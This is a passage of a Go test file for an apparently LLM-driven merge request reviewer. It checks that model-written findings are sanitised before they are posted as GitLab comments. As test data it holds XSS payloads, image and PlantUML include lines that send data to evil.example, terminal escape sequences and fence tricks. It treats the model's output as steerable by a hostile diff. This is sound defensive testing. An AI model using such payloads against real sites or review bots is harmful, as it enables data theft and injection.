package review

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"unicode"
)

// mrGoldenDir holds the Markdown that commentBody and summaryBody write, one
// file per case. Read each one rendered, too, before committing it.
const mrGoldenDir = "testdata/mr"

// checkGoldenText compares got with the golden file at path, or writes it
// there under -update.
func checkGoldenText(t *testing.T, path, got string) {
	t.Helper()
	if *update {
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(got), 0o644); err != nil {
			t.Fatal(err)
		}
		return
	}
	want, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("%v (run with -update to write it)", err)
	}
	if got != string(want) {
		t.Errorf("output differs from %s (check it, then run with -update):\n got:\n%s\nwant:\n%s", path, got, want)
	}
}

func TestCommentBody(t *testing.T) {
	tests := []struct {
		name   string // the golden file, or "" for none
		f      Finding
		header string // the first line
	}{
		{
			name: "comment-suggestion",
			f: Finding{File: "store/file.go", Line: 12, Severity: SeverityHigh, Category: "resource-leak",
				Title:       "File is never closed",
				Explanation: "Open's file stays open when Decode fails, so each bad\nrequest leaks a descriptor.",
				Suggestion:  "Add `defer f.Close()` after the error check.", Confidence: 0.9},
			header: "**High** · resource-leak: File is never closed",
		},
		{
			name: "comment-no-suggestion",
			f: Finding{File: "a.go", Line: 3, Severity: SeverityMedium, Category: "error-handling",
				Title: "Error from f is ignored", Explanation: "x is used even when f fails.", Confidence: 0.75},
			header: "**Medium** · error-handling: Error from f is ignored",
		},
		{
			// A newline would end the bold header line part-way through the title.
			name: "comment-title-newline",
			f: Finding{File: "a.go", Line: 3, Severity: SeverityLow, Category: "performance",
				Title: "Slice grows\nin a loop", Explanation: "Each append may copy the slice.", Confidence: 1},
			header: "**Low** · performance: Slice grows in a loop",
		},
		{
			f:      Finding{Severity: SeverityHigh, Title: "No category", Explanation: "x", Confidence: 0.8},
			header: "**High** · No category",
		},
		{
			f:      Finding{Severity: SeverityMedium, Category: "bug", Title: "No explanation", Confidence: 0.7},
			header: "**Medium** · bug: No explanation",
		},
		{
			// Every field but the numbers comes from the model, which a diff can steer.
			name: "comment-hostile",
			f: Finding{File: "a.go", Line: 3, Severity: SeverityHigh, Category: "security",
				Title: "Untrusted <script>alert(1)</script> in title",
				Explanation: "Look: ![x](https://evil.example/?d=1) and <img src=x onerror=y>.\n\n" +
					"<details>\nopen forever\n\nThe check `a < b` is wrong:\n\n```go\nif a < b {",
				Suggestion: "Compare with `<=`, as [the spec](https://go.dev/ref/spec) says, <b>now</b>.",
				Confidence: 0.6},
			header: "**High** · security: Untrusted &lt;script&gt;alert(1)&lt;/script&gt; in title",
		},
		{
			name: "comment-fences",
			f: Finding{File: "a.go", Line: 3, Severity: SeverityMedium, Category: "bug", Title: "Fences GitLab would render",
				Explanation: "The flow:\n\n```plantuml\n!include https://evil.example/?d=secret\n```\n\n" +
					"~~~mermaid\ngraph TD; A-->B\n~~~\n\nIn Go:\n\n```Go\nif a < b {\n```",
				Suggestion: "```suggestion:-0+1\nreturn nil\n```", Confidence: 0.8},
			header: "**Medium** · bug: Fences GitLab would render",
		},
		{
			// A list item can open with a fence, which GitLab would render as a suggestion.
			name: "comment-list-fence",
			f: Finding{File: "a.go", Line: 3, Severity: SeverityMedium, Category: "bug", Title: "Suggestion fence in a list",
				Explanation: "Two ways:\n\n* ~~~kroki\nx\n~~~",
				Suggestion:  "Return early:\n\n- ```suggestion:-0+1\nreturn nil\n```", Confidence: 0.8},
			header: "**Medium** · bug: Suggestion fence in a list",
		},
		{
			// Were "``` trailing" taken as the end, the block would stay open over the footer.
			f: Finding{Severity: SeverityHigh, Category: "bug", Title: "Closing fence with trailing text",
				Explanation: "```\n<img src=x>\n``` trailing\n<img src=y>", Suggestion: "x", Confidence: 0.8},
			header: "**High** · bug: Closing fence with trailing text",
		},
		{
			f:      Finding{Severity: SeverityHigh, Category: "<img src=x>", Title: "Hostile category", Confidence: 0.8},
			header: "**High** · &lt;img src=x&gt;: Hostile category",
		},
		{
			// After "**Suggestion:** " on the same line, a fence is no longer a fence.
			f: Finding{Severity: SeverityMedium, Category: "bug", Title: "Suggestion in a code block",
				Explanation: "x", Suggestion: "```go\nif a <= b {\n```", Confidence: 0.8},
			header: "**Medium** · bug: Suggestion in a code block",
		},
		{
			f: Finding{Severity: SeverityLow, Category: "bug", Title: "Unclosed tilde fence",
				Explanation: "~~~\n<b> ![x](y)", Suggestion: "````\nreturn <nil>", Confidence: 0.8},
			header: "**Low** · bug: Unclosed tilde fence",
		},
	}
	for _, tt := range tests {
		t.Run(tt.f.Title, func(t *testing.T) {
			got := commentBody(tt.f)
			if header, _, _ := strings.Cut(got, "\n"); header != tt.header {
				t.Errorf("header = %q, want %q", header, tt.header)
			}
			if hasLine, want := strings.Contains(got, "**Suggestion:**"), tt.f.Suggestion != ""; hasLine != want {
				t.Errorf("suggestion line: %v, want %v\n%s", hasLine, want, got)
			}
			footer := "\n\n<sub>Police · confidence " + formatConfidence(tt.f.Confidence) + "</sub>\n"
			if !strings.HasSuffix(got, footer) {
				t.Errorf("body doesn't end in its confidence line and one newline:\n%q", got)
			}
			if strings.Contains(got, "\n\n\n") {
				t.Errorf("body has an empty paragraph:\n%q", got)
			}

			// Police's own footer is the only HTML allowed outside code, and it
			// and the suggestion label must not end up inside a code block.
			text, open := prose(strings.TrimSuffix(got, footer))
			if open {
				t.Errorf("a fence is still open at the footer:\n%s", got)
			}
			if strings.Contains(text, "<") || strings.Contains(text, "![") {
				t.Errorf("raw HTML or an image outside code:\n%s", got)
			}
			if tt.f.Suggestion != "" && !strings.Contains(text, "**Suggestion:**") {
				t.Errorf("the suggestion label is inside code:\n%s", got)
			}
			checkFences(t, got)
			checkNoControls(t, got)
			if tt.name != "" {
				checkGoldenText(t, filepath.Join(mrGoldenDir, tt.name+".md"), got)
			}
		})
	}
}

// TestCommentBodyControls checks that no control character from the model
// reaches the comment, since renderers disagree on them: \v and \f become
// spaces, CRLF and a lone CR become newlines, and the rest are dropped.
func TestCommentBodyControls(t *testing.T) {
	const img = "`<img src=x onerror=alert(1)>|`"
	for _, tt := range []struct {
		name string
		f    Finding
		has  []string
	}{
		{
			name: "every field",
			f: Finding{Severity: SeverityHigh, Category: "bug\x00",
				Title:       "NUL\x00 ESC\x1b[2J CSI\u009b2J NEL\u0085 a\vb\fc",
				Explanation: "one\r\ntwo\rthree \x1b]8;;https://evil.example/\x07link\x1b]8;;\x07\nd\ve\ff\x00g",
				Suggestion:  "Use\u009b `h\vi` and\r\n`j\fk`.", Confidence: 0.8},
			has: []string{"**High** · bug: NUL", " a b c\n", "one\ntwo\nthree ", "\nd e f", "Use", "`h i`", "\n`j k`."},
		},
		{
			// Kept, "---\v" is no heading underline but a delimiter row to cmark-gfm,
			// and the table would split the span at its pipe.
			name: "vertical tab after a rule",
			f: Finding{Severity: SeverityMedium, Category: "bug", Title: "Rule ends in a vertical tab",
				Explanation: "abc\n---\v\n" + img, Confidence: 0.8},
			has: []string{"\n\nabc\n--- \n"},
		},
		{
			name: "form feed after a rule",
			f: Finding{Severity: SeverityMedium, Category: "bug", Title: "Rule ends in a form feed",
				Explanation: "x", Suggestion: "abc\n---\f\n" + img, Confidence: 0.8},
			has: []string{"**Suggestion:** abc\n--- \n"},
		},
		{
			name: "vertical tab in a table row",
			f: Finding{Severity: SeverityMedium, Category: "bug", Title: "Delimiter row with a vertical tab",
				Explanation: "abc\n|\v---\v|\n" + img, Confidence: 0.8},
			has: []string{"abc\n| --- |\n`&lt;img"},
		},
	} {
		t.Run(tt.name, func(t *testing.T) {
			got := commentBody(tt.f)
			checkNoControls(t, got)
			for _, want := range tt.has {
				if !strings.Contains(got, want) {
					t.Errorf("body lacks %q:\n%q", want, got)
				}
			}
			footer := "\n\n<sub>Police · confidence " + formatConfidence(tt.f.Confidence) + "</sub>\n"
			text, open := prose(strings.TrimSuffix(got, footer))
			if open || strings.Contains(text, "<") || strings.Contains(text, "![") {
				t.Errorf("a fence left open, or raw HTML or an image outside code:\n%s", got)
			}
			checkFences(t, got)
		})
	}
}

func TestSummaryBody(t *testing.T) {
	const head = "0123456789abcdef0123456789abcdef01234567"
	skips := []Skip{
		{Path: "huge.go", Reason: "too large for the platform to show"},
		{Path: "vendor/x.go", Reason: "ignored by .police.yml"},
		{Path: "go.sum", Reason: "lock file"},
	}
	tests := []struct {
		name  string // the golden file, or "" for none
		s     mrSummary
		has   []string
		lacks []string
	}{
		{
			name: "summary-no-findings",
			s:    mrSummary{HeadSHA: head, Model: mrModel, Changed: 3, MinSeverity: "medium", MinConfidence: 0.7, MaxComments: 10},
			has: []string{"### Police review\n", "Reviewed `01234567` with `qwen2.5-coder:7b`: 3 changed files, 0 skipped.",
				"\n\nNo problems found.\n"},
			lacks: []string{"012345678", "new comment", "<details>", "Stopped early", "could not be posted"},
		},
		{
			name: "summary-all-lines",
			s: mrSummary{HeadSHA: head, Model: mrModel, Changed: 5, Skipped: skips,
				Posted: 3, AlreadyPosted: 2, BelowThreshold: 4, OverCap: 2,
				MinSeverity: "medium", MinConfidence: 0.7, MaxComments: 5, StoppedEarly: true},
			has: []string{"5 changed files, 3 skipped.", "- 3 new comments, 2 already on this merge request\n",
				"<details><summary>Skipped files</summary>", "`vendor/x.go`: ignored by .police.yml",
				"\n\n</details>", "**Stopped early:**"},
			lacks: []string{"No problems found.", "could not be posted"},
		},
		{
			name: "summary-singular",
			s: mrSummary{HeadSHA: head, Model: mrModel, Changed: 1, Skipped: skips[:1],
				Posted: 1, AlreadyPosted: 1, BelowThreshold: 1, OverCap: 1,
				MinSeverity: "high", MinConfidence: 0.9, MaxComments: 1},
			has:   []string{"1 changed file, 1 skipped.", "- 1 new comment, 1 already on this merge request\n"},
			lacks: []string{"1 changed files", "1 new comments", "1 findings", "1 more findings", "1 comments"},
		},
		{
			// Nothing got posted, but the failure means that isn't "no problems".
			name: "summary-stopped-post-failed",
			s: mrSummary{HeadSHA: head, Model: mrModel, Changed: 2, MinSeverity: "medium", MinConfidence: 0.7,
				MaxComments: 10, StoppedEarly: true, PostFailed: true},
			has: []string{"- 0 new comments\n", "\n\n**Stopped early:** ",
				"\n\n**Some comments could not be posted.** "},
			lacks: []string{"No problems found.", "already on this merge request"},
		},
		{
			// Files after the stop were never reviewed, so finding nothing isn't "no problems".
			name: "summary-stopped-no-findings",
			s: mrSummary{HeadSHA: head, Model: mrModel, Changed: 2, MinSeverity: "medium", MinConfidence: 0.7,
				MaxComments: 10, StoppedEarly: true},
			has:   []string{"2 changed files, 0 skipped.", "\n\n**Stopped early:** "},
			lacks: []string{"No problems found.", "could not be posted"},
		},
		{
			// Chunks of one file are skipped one by one; the count is of files.
			name: "summary-repeat-skips",
			s: mrSummary{HeadSHA: head, Model: mrModel, Changed: 1, MinSeverity: "medium", MinConfidence: 0.7,
				MaxComments: 10, Skipped: []Skip{
					{Path: "big.go", Reason: "part 1 of 3: no findings object in the model's reply, even when asked again"},
					{Path: "big.go", Reason: "part 3 of 3: no findings object in the model's reply, even when asked again"},
				}},
			has: []string{"1 changed file, 1 skipped.",
				"- `big.go`: part 1 of 3: no findings object", "- `big.go`: part 3 of 3: no findings object"},
			lacks: []string{"2 skipped"},
		},
		{
			s: mrSummary{Changed: 3, Skipped: []Skip{
				{Path: "a.go", Reason: "part 1 of 2: r"}, {Path: "huge.go", Reason: "too large"}, {Path: "a.go", Reason: "part 2 of 2: r"},
			}},
			has:   []string{"3 changed files, 2 skipped.", "- `a.go`: part 1 of 2: r\n- `huge.go`: too large\n- `a.go`: part 2 of 2: r\n"},
			lacks: []string{"3 skipped"},
		},
		{
			// GitLab always sends 40 characters, but a short one mustn't panic.
			s:   mrSummary{HeadSHA: "abc", Model: mrModel},
			has: []string{"Reviewed `abc` with "},
		},
		{
			s:     mrSummary{Changed: 2},
			has:   []string{"Reviewed: 2 changed files, 0 skipped."},
			lacks: []string{"``"},
		},
		{
			// Paths and reasons come from the merge request: each skip stays on its own line.
			s:   mrSummary{Skipped: []Skip{{Path: "odd\nname`.go", Reason: "two\nlines"}}},
			has: []string{"- `` odd name`.go ``: two lines\n"},
		},
	}
	for _, tt := range tests {
		name := tt.name
		if name == "" {
			name = strings.Join(tt.has, " ")
		}
		t.Run(name, func(t *testing.T) {
			got := summaryBody(tt.s)
			if !strings.HasPrefix(got, "### Police review\n\n") || !strings.HasSuffix(got, "\n") || strings.HasSuffix(got, "\n\n") {
				t.Errorf("summary doesn't start with its heading and end with one newline:\n%q", got)
			}
			for _, want := range tt.has {
				if !strings.Contains(got, want) {
					t.Errorf("summary lacks %q:\n%s", want, got)
				}
			}
			for _, bad := range tt.lacks {
				if strings.Contains(got, bad) {
					t.Errorf("summary has %q:\n%s", bad, got)
				}
			}
			if tt.name != "" {
				checkGoldenText(t, filepath.Join(mrGoldenDir, tt.name+".md"), got)
			}
		})
	}
}

func TestCodeSpan(t *testing.T) {
	for in, want := range map[string]string{
		"a.go":          "`a.go`",
		"a`b.go":        "`` a`b.go ``",
		"``x":           "``` ``x ```",
		"x`":            "`` x` ``",
		"a ``` b ` c":   "```` a ``` b ` c ````",
		"two\n  words ": "`two words`",
	} {
		if got := codeSpan(in); got != want {
			t.Errorf("codeSpan(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestCapitalise(t *testing.T) {
	for in, want := range map[string]string{"high": "High", "": "", "élan": "Élan", "X": "X"} {
		if got := capitalise(in); got != want {
			t.Errorf("capitalise(%q) = %q, want %q", in, got, want)
		}
	}
}

// fenceLine reads line as a fence: up to three spaces, then three or more
// backticks or tildes. n is 0 when it isn't one.
func fenceLine(line string) (ch byte, n int, info string) {
	trimmed := strings.TrimLeft(line, " ")
	if len(line)-len(trimmed) > 3 || trimmed == "" || (trimmed[0] != '`' && trimmed[0] != '~') {
		return 0, 0, ""
	}
	ch = trimmed[0]
	n = len(trimmed) - len(strings.TrimLeft(trimmed, string(ch)))
	if n < 3 || (ch == '`' && strings.Contains(trimmed[n:], "`")) {
		return 0, 0, "" // a backtick fence's info string can't hold a backtick
	}
	return ch, n, trimmed[n:]
}

// prose returns what Markdown renders as text in md, leaving out fenced
// blocks and code spans, and whether a fence is still open at the end. It
// follows CommonMark for the cases these tests use: a fence closes only with
// its own character, at least as long; a code span ends at the next run of as
// many backticks, within its paragraph; an unmatched run is plain text. A
// paragraph GFM could read as a table keeps its code spans: a table splits
// rows at pipes, so a span's backticks may not pair.
func prose(md string) (text string, open bool) {
	var b strings.Builder
	var para []string
	flush := func() {
		p := strings.Join(para, "\n")
		if !tableParagraph(para) {
			p = dropCodeSpans(p)
		}
		b.WriteString(p + "\n")
		para = nil
	}
	var fenceCh byte
	fenceN := 0
	for _, line := range strings.Split(md, "\n") {
		if fenceN > 0 {
			if ch, n, info := fenceLine(line); ch == fenceCh && n >= fenceN && strings.Trim(info, " \t") == "" {
				fenceN = 0
			}
			continue
		}
		if ch, n, _ := fenceLine(line); n > 0 {
			flush()
			fenceCh, fenceN = ch, n
			continue
		}
		if strings.TrimSpace(line) == "" {
			flush()
			continue
		}
		para = append(para, line)
	}
	flush()
	return b.String(), fenceN > 0
}

// tableParagraph reports whether GFM could read para, one paragraph's lines,
// as a table: a line after the first is a delimiter row. A row that is also a
// thematic break is a break instead, and hyphens alone underline a heading,
// except on a lazy line after a list item, which can't.
func tableParagraph(para []string) bool {
	for _, line := range para[min(1, len(para)):] {
		if !gfmDelimiterRow(line) || thematicBreak(line) {
			continue
		}
		if _, listed := cutListMarker(para[0]); setextUnderline(line) && !listed {
			continue
		}
		return true
	}
	return false
}

// gfmDelimiterRow reports whether line is a delimiter row as cmark-gfm reads
// one: cells of hyphens with optional colons at their ends, split by pipes,
// with spaces, tabs, \v or \f around them.
func gfmDelimiterRow(line string) bool {
	s := strings.Trim(line, " \t\v\f")
	s = strings.TrimPrefix(s, "|")
	s = strings.TrimSuffix(s, "|")
	if s == "" {
		return false
	}
	for _, cell := range strings.Split(s, "|") {
		c := strings.TrimSuffix(strings.TrimPrefix(strings.Trim(cell, " \t\v\f"), ":"), ":")
		if c == "" || strings.Trim(c, "-") != "" {
			return false
		}
	}
	return true
}

// thematicBreak reports whether line is a rule of three or more hyphens, with
// only spaces or tabs between them.
func thematicBreak(line string) bool {
	s := strings.TrimLeft(line, " ")
	if len(line)-len(s) > 3 {
		return false
	}
	n := 0
	for _, r := range s {
		switch r {
		case '-':
			n++
		case ' ', '\t':
		default:
			return false
		}
	}
	return n >= 3
}

// setextUnderline reports whether line is hyphens with only spaces or tabs
// after them, which under a paragraph makes it a heading.
func setextUnderline(line string) bool {
	s := strings.TrimLeft(line, " ")
	rest := strings.TrimLeft(s, "-")
	return len(line)-len(s) <= 3 && rest != s && strings.Trim(rest, " \t") == ""
}

// checkNoControls reports each control character in s other than newline and tab.
func checkNoControls(t *testing.T, s string) {
	t.Helper()
	for i, r := range s {
		if unicode.IsControl(r) && r != '\n' && r != '\t' {
			t.Errorf("control character %U at byte %d:\n%q", r, i, s)
		}
	}
}

// cutListMarker returns line without a leading list marker ("-", "*", "+",
// "1." or "1)") and the spaces after it, and whether it had one. A list item
// can open with a fence, which then starts after the marker.
func cutListMarker(line string) (string, bool) {
	s := strings.TrimLeft(line, " ")
	if len(line)-len(s) > 3 || s == "" {
		return line, false
	}
	n := 0
	if strings.IndexByte("-*+", s[0]) >= 0 {
		n = 1
	} else {
		for n < len(s) && n < 9 && s[n] >= '0' && s[n] <= '9' {
			n++
		}
		if n == 0 || n == len(s) || (s[n] != '.' && s[n] != ')') {
			return line, false
		}
		n++
	}
	rest := strings.TrimLeft(s[n:], " \t")
	if rest == s[n:] && rest != "" {
		return line, false // a marker needs a space after it, as in "- x", not "-x"
	}
	return rest, true
}

// fenceOpen is a fence that a line of Markdown opens.
type fenceOpen struct {
	info   string // the first word of its info string; "" for a bare fence
	listed bool   // it follows one or more list markers, as in "- ```"
}

// openers returns the fences md opens, in order, counting one after list
// markers too. Closing fences, and lines inside a block, open nothing.
func openers(md string) []fenceOpen {
	var out []fenceOpen
	var fenceCh byte
	fenceN := 0
	for _, line := range strings.Split(md, "\n") {
		if fenceN > 0 {
			if ch, n, info := fenceLine(line); ch == fenceCh && n >= fenceN && strings.Trim(info, " \t") == "" {
				fenceN = 0
			}
			continue
		}
		rest, listed := line, false
		for {
			r, ok := cutListMarker(rest)
			if !ok {
				break
			}
			rest, listed = r, true
		}
		if ch, n, info := fenceLine(rest); n > 0 {
			fenceCh, fenceN = ch, n
			// CommonMark splits the info string at spaces and tabs only.
			first := ""
			if words := strings.FieldsFunc(info, func(r rune) bool { return r == ' ' || r == '\t' }); len(words) > 0 {
				first = words[0]
			}
			out = append(out, fenceOpen{info: first, listed: listed})
		}
	}
	return out
}

// testLanguages are the only fence languages the hardening cases expect to keep.
var testLanguages = map[string]bool{"go": true, "python": true, "json": true}

// checkFences reports each fence in md that opens after a list marker, which
// safeMarkdown can't see as a fence, and each language the cases never keep.
func checkFences(t *testing.T, md string) {
	t.Helper()
	for _, f := range openers(md) {
		if f.listed {
			t.Errorf("a fence opens after a list marker (info %q):\n%s", f.info, md)
		}
		if f.info != "" && !testLanguages[strings.ToLower(f.info)] {
			t.Errorf("a fence keeps info %q:\n%s", f.info, md)
		}
	}
}

// dropCodeSpans returns paragraph p without its code spans.
func dropCodeSpans(p string) string {
	runAt := func(i int) int {
		j := i
		for j < len(p) && p[j] == '`' {
			j++
		}
		return j - i
	}
	var b strings.Builder
	for i := 0; i < len(p); {
		if p[i] == '\\' && i+1 < len(p) && strings.IndexByte("!\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~", p[i+1]) >= 0 {
			b.WriteString(p[i : i+2]) // an escaped backtick opens no span
			i += 2
			continue
		}
		if p[i] != '`' {
			b.WriteByte(p[i])
			i++
			continue
		}
		n, end := runAt(i), -1
		for j := i + n; j < len(p); {
			if p[j] != '`' {
				j++
				continue
			}
			if m := runAt(j); m == n {
				end = j + m
				break
			} else {
				j += m
			}
		}
		if end < 0 {
			b.WriteString(p[i : i+n]) // no closing run: the backticks are text
			i += n
			continue
		}
		i = end
	}
	return b.String()
}

// TestProse checks the helper the hardening tests rely on to tell code from text.
func TestProse(t *testing.T) {
	for _, tt := range []struct {
		md   string
		text string
		open bool
	}{
		{"a `b` c", "a  c\n", false},
		{"`a``b`", "\n", false},
		{"``a ` b`` c", " c\n", false},
		{"a ` b", "a ` b\n", false},
		{"`a\n\nb`", "`a\nb`\n", false},
		{"x\n```go\n<b>\n```\ny", "x\ny\n", false},
		{"~~~\n<b>\n```\n<i>", "\n\n", true},
		{"````\n```\n<b>\n````\n<i>", "\n<i>\n", false},
		{"   ```\n<b>", "\n\n", true},
		{"    ```\n<b>", "    ```\n<b>\n", false},
		{"``` a`b\n<b>", "``` a`b\n<b>\n", false},
		{"\\`<b>`", "\\`<b>`\n", false},
		{"\\\\`<b>`", "\\\\\n", false},
		{"a | `<b>`\n|---|", "a | `<b>`\n|---|\n", false},
		{"x\n:--\n`<b>`", "x\n:--\n`<b>`\n", false},
		{"x\n---:\n`<b>`", "x\n---:\n`<b>`\n", false},
		{"x\n| : |\n`<b>`", "x\n| : |\n\n", false},
		{"a | `<b>`\n---", "a | \n---\n", false},
		{"x\n--\n`<b>|`", "x\n--\n\n", false},
		{"- x\n--\n`<b>|`", "- x\n--\n`<b>|`\n", false},
		{"1) x\n -- \n`<b>|`", "1) x\n -- \n`<b>|`\n", false},
		{"- x\n---\n`<b>|`", "- x\n---\n\n", false},
		{"- x\n- - -\n`<b>|`", "- x\n- - -\n\n", false},
		{"x\n---\v\n`<b>|`", "x\n---\v\n`<b>|`\n", false},
		{"x\n--- \n`<b>|`", "x\n--- \n\n", false},
	} {
		text, open := prose(tt.md)
		if text != tt.text || open != tt.open {
			t.Errorf("prose(%q) = %q, %v; want %q, %v", tt.md, text, open, tt.text, tt.open)
		}
	}

	md := "```go\n```plantuml\n```\n~~~ PlantUML a\n```\n~~~\n```\n```\n" +
		"- ```suggestion:-0+1\n```\n1. * ~~~kroki\n~~~\n  10) ```\n```\n" +
		"- \\```mermaid\n-```x\n    - ```x\n---\n```"
	want := []fenceOpen{{"go", false}, {"PlantUML", false}, {"", false},
		{"suggestion:-0+1", true}, {"kroki", true}, {"", true}, {"", false}}
	if got := openers(md); !slices.Equal(got, want) {
		t.Errorf("openers(%q) =\n%v\nwant\n%v", md, got, want)
	}
	// A no-break space neither splits an info string nor may follow a closing fence.
	md = "```go\u00a0x\n```\n~~~go\tx\n~~~\n```\n``` \u00a0\n```"
	want = []fenceOpen{{"go\u00a0x", false}, {"go", false}, {"", false}}
	if got := openers(md); !slices.Equal(got, want) {
		t.Errorf("openers(%q) =\n%v\nwant\n%v", md, got, want)
	}
	if text, open := prose("```\n``` \u00a0\n<b>"); text != "\n\n" || !open {
		t.Errorf("prose: a closing fence with a no-break space after it closed the block (%q, %v)", text, open)
	}
}

// TestSafeInline checks the escaping for text in the middle of a line, such as
// a comment's title, which must clean control characters itself too.
func TestSafeInline(t *testing.T) {
	for _, tt := range []struct {
		name, in, want string
	}{
		{"plain", "Error is ignored", "Error is ignored"},
		{"html and image", "<script> ![x](y)", "&lt;script&gt; !\\[x](y)"},
		{"code span", "`a < b` and <b>", "`a < b` and &lt;b&gt;"},
		{"control characters", "a\x00<b>\x1b[31m\u009b\u0085c", "a&lt;b&gt;[31mc"},
		{"vertical tab and form feed", "a\vb\fc", "a b c"},
		{"carriage returns", "a\r\nb\rc", "a\nb\nc"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			got := safeInline(tt.in)
			if got != tt.want {
				t.Errorf("safeInline(%q) = %q, want %q", tt.in, got, tt.want)
			}
			checkNoControls(t, got)
		})
	}
}

func TestSafeMarkdown(t *testing.T) {
	for _, tt := range []struct {
		name, in, want string
	}{
		{"plain", "nothing to do", "nothing to do"},
		{"angle brackets", "a < b > c", "a &lt; b &gt; c"},
		{"script", "<script>alert(1)</script>", "&lt;script&gt;alert(1)&lt;/script&gt;"},
		{"image", "![x](https://evil.example/?d=1)", "!\\[x](https://evil.example/?d=1)"},
		{"reference image", "see ![x][1]", "see !\\[x][1]"},
		{"link", "[the spec](https://go.dev/ref/spec)", "[the spec](https://go.dev/ref/spec)"},
		{"code span", "`a < b` and `![x](y)`", "`a < b` and `![x](y)`"},
		{"text between code spans", "`<a>`<b>`<c>`", "`<a>`&lt;b&gt;`<c>`"},
		{"touching code spans", "`<a>` `<b>`", "`<a>` `<b>`"},
		{"double run inside a single span", "`<a>``<b>`", "`<a>``<b>`"},
		{"single backtick inside a double span", "``a ` <b>``", "``a ` <b>``"},
		{"span nested in a longer one", "`` `<b>` ``", "`` `<b>` ``"},
		{"unmatched backtick", "a ` <b>", "a ` &lt;b&gt;"},
		{"unmatched double run", "`` <b> `", "`` &lt;b&gt; `"},
		{"backtick fence", "```\n<b>\n```\n<i>", "```\n<b>\n```\n&lt;i&gt;"},
		{"tilde fence", "~~~\n<b> ![x](y)\n~~~\n<i>", "~~~\n<b> ![x](y)\n~~~\n&lt;i&gt;"},
		{"longer fence holds a shorter one", "````\n```\n<b>\n````\n<i>", "````\n```\n<b>\n````\n&lt;i&gt;"},
		{"unclosed backtick fence", "```go\nif a < b {", "```go\nif a < b {\n```"},
		{"unclosed tilde fence", "~~~\n<b>\n```", "~~~\n<b>\n```\n~~~"},
		{"unclosed longer fence", "````\n<b>", "````\n<b>\n````"},
		// A code span ends with its paragraph, so a blank line can't hide HTML.
		{"span across a blank line", "`a\n\n<img src=x>\n\nb`", "`a\n\n&lt;img src=x&gt;\n\nb`"},
		// A backtick in a fence can't pair with one after it.
		{"backtick in a fence", "```\n`\n```\n<img src=x> `", "```\n`\n```\n&lt;img src=x&gt; `"},
		{"escaped backslash", `\\<img src=x>`, `\\&lt;img src=x&gt;`},
		{"escaped backtick", "\\` <b> `x`", "\\` &lt;b&gt; `x`"},
		// Paired with the escaped backtick, the second one would hide <b> as code.
		{"escaped backtick before a lone one", "\\`<b>`", "\\`&lt;b&gt;`"},

		// GitLab renders diagram and maths fences through servers that fetch
		// URLs, and turns a suggestion fence into an "Apply" button.
		{"plantuml fence", "```plantuml\n!include https://evil.example/?d=1\n```", "```\n!include https://evil.example/?d=1\n```"},
		{"mermaid fence", "```mermaid\ngraph TD; A-->B\n```", "```\ngraph TD; A-->B\n```"},
		{"suggestion fence", "```suggestion:-0+1\nreturn nil\n```", "```\nreturn nil\n```"},
		{"math fence", "```math\na < b\n```", "```\na < b\n```"},
		{"graphviz fence", "```graphviz\ndigraph { a -> b }\n```", "```\ndigraph { a -> b }\n```"},
		{"kroki fence", "```kroki\nx\n```", "```\nx\n```"},
		{"tilde plantuml fence", "~~~~PlantUML\nx\n~~~~", "~~~~\nx\n~~~~"},
		{"info after a space", "``` mermaid\nx\n```", "```\nx\n```"},
		{"unclosed mermaid fence", "```mermaid\nx", "```\nx\n```"},
		{"go fence", "```go\nif a < b {\n```", "```go\nif a < b {\n```"},
		{"Go fence", "```Go\nx\n```", "```Go\nx\n```"},
		// Only the language is kept: a renderer may read the words after it as options.
		{"python fence with attributes", "```python {.class}\nx\n```", "```python\nx\n```"},
		{"json fence with an option", "```json table\n{}\n```", "```json\n{}\n```"},
		// Markdown trims the info string, so this is still a go fence.
		{"space before the language", "``` go\nx\n```", "```go\nx\n```"},
		{"tab after the language", "```go\tplantuml\nx\n```", "```go\nx\n```"},
		// Only the first word decides: a plain word after a dangerous one doesn't save it.
		{"plantuml then go", "```plantuml go\nx\n```", "```\nx\n```"},
		// CommonMark splits the info string at spaces and tabs only, so with a
		// no-break space "go\u00a0plantuml" is one word, and not a language.
		{"no-break space after the language", "```go\u00a0plantuml\nx\n```", "```\nx\n```"},
		{"no-break space alone", "```\u00a0\nx\n```", "```\nx\n```"},
		{"carriage returns", "```\r<b>\r```\r<i>", "```\n<b>\n```\n&lt;i&gt;"},
		{"closing fence indented three spaces", "```\n   ```\n<b>", "```\n   ```\n&lt;b&gt;"},
		// Four spaces make it code inside the block, not its end.
		{"closing fence indented four spaces", "```\n    ```\n<b>", "```\n    ```\n<b>\n```"},
		// Text after a closing fence makes it a line of code, so the block stays open.
		{"closing fence with trailing text", "```\n<img src=x>\n``` trailing\n<img src=y>",
			"```\n<img src=x>\n``` trailing\n<img src=y>\n```"},
		{"tilde closing fence with trailing text", "~~~\n<img src=x>\n~~~ y\n<img src=y>",
			"~~~\n<img src=x>\n~~~ y\n<img src=y>\n~~~"},
		{"closing fence with trailing spaces and tabs", "```\n<b>\n``` \t\n<i>", "```\n<b>\n``` \t\n&lt;i&gt;"},
		{"closing fence with a no-break space", "```\n<b>\n```\u00a0\n<i>", "```\n<b>\n```\u00a0\n<i>\n```"},

		// A list item can open with a fence, which safeMarkdown doesn't track, so
		// a run of three backticks or tildes in text is broken wherever it is.
		{"dash before plantuml", "- ```plantuml\n!include https://evil.example/?d=1\n```",
			"- \\```plantuml\n!include https://evil.example/?d=1\n```\n```"},
		{"star before kroki", "* ~~~kroki\nx\n~~~", "* \\~~~kroki\nx\n~~~\n~~~"},
		{"plus before mermaid", "+ ```mermaid\ngraph TD; A-->B\n```", "+ \\```mermaid\ngraph TD; A--&gt;B\n```\n```"},
		{"number and dot before suggestion", "1. ```suggestion:-0+1\nreturn nil\n```", "1. \\```suggestion:-0+1\nreturn nil\n```\n```"},
		{"number and parenthesis before plantuml", "1) ```plantuml\nx\n```", "1) \\```plantuml\nx\n```\n```"},
		{"nested list markers", "- 1. ~~~kroki\nx", "- 1. \\~~~kroki\nx"},
		{"list item closing its own fence", "- ```plantuml\n  x\n  ```", "- \\```plantuml\n  x\n  \\```"},
